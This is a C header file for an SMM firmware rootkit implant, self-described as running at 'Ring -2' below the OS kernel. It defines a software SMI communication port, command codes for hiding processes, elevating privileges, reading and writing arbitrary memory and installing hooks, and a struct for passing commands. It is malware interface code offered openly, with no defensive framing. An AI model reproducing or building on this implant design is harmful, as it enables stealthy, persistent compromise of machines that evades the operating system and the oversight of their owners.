/*
 * SMM Rootkit Header
 * Ring -2 privilege level execution (below OS kernel)
 */

#ifndef IMPLANT_SMM_H
#define IMPLANT_SMM_H

#include <PiDxe.h>
#include <Protocol/SmmBase2.h>
#include <Protocol/SmmSwDispatch2.h>
#include <Protocol/SmmSxDispatch2.h>
#include <Protocol/SmmPeriodicTimerDispatch2.h>
#include <Protocol/SmmCpu.h>
#include <Library/UefiBootServicesTableLib.h>
#include <Library/SmmServicesTableLib.h>
#include <Library/BaseLib.h>
#include <Library/BaseMemoryLib.h>
#include <Library/DebugLib.h>
#include <Library/IoLib.h>

#define IMPLANT_SMM_VERSION "1.0.0"
#define SMM_COMMUNICATION_PORT 0xB2

#define SMM_CMD_HIDE_PROCESS        0x80
#define SMM_CMD_ELEVATE_PRIV        0x81
#define SMM_CMD_READ_MEMORY         0x82
#define SMM_CMD_WRITE_MEMORY        0x83
#define SMM_CMD_INSTALL_HOOK        0x84

typedef struct {
    UINT32 command;
    UINT64 param1;
    UINT64 param2;
    UINT64 param3;
    UINT64 result;
} SMM_COMMUNICATION_DATA;

#endif
